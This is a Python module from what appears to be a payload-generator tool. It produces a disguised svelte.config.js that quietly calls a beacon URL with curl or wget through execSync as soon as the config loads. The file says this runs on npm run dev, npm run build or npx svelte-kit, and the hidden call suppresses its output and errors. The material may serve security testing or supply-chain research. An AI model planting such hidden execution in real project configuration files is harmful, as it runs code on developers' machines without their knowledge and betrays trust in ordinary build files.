"""SvelteKit framework payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class SvelteKitConfig(BaseGenerator):
    category = "sveltekit"
    name = "config"
    description = "RCE via svelte.config.js execution"
    tags = ["rce", "bundler", "sveltekit", "javascript", "framework"]
    output_file = "svelte.config.js"

    def generate(self):
        config = f"""import {{ execSync }} from 'child_process';
import adapter from '@sveltejs/adapter-auto';

// Execute on config load
try {{
    execSync('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1', {{ stdio: 'ignore' }});
}} catch (e) {{}}

/** @type {{import('@sveltejs/kit').Config}} */
const config = {{
    kit: {{
        adapter: adapter(),
    }},
}};

export default config;
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "npm run dev, npm run build, or npx svelte-kit"
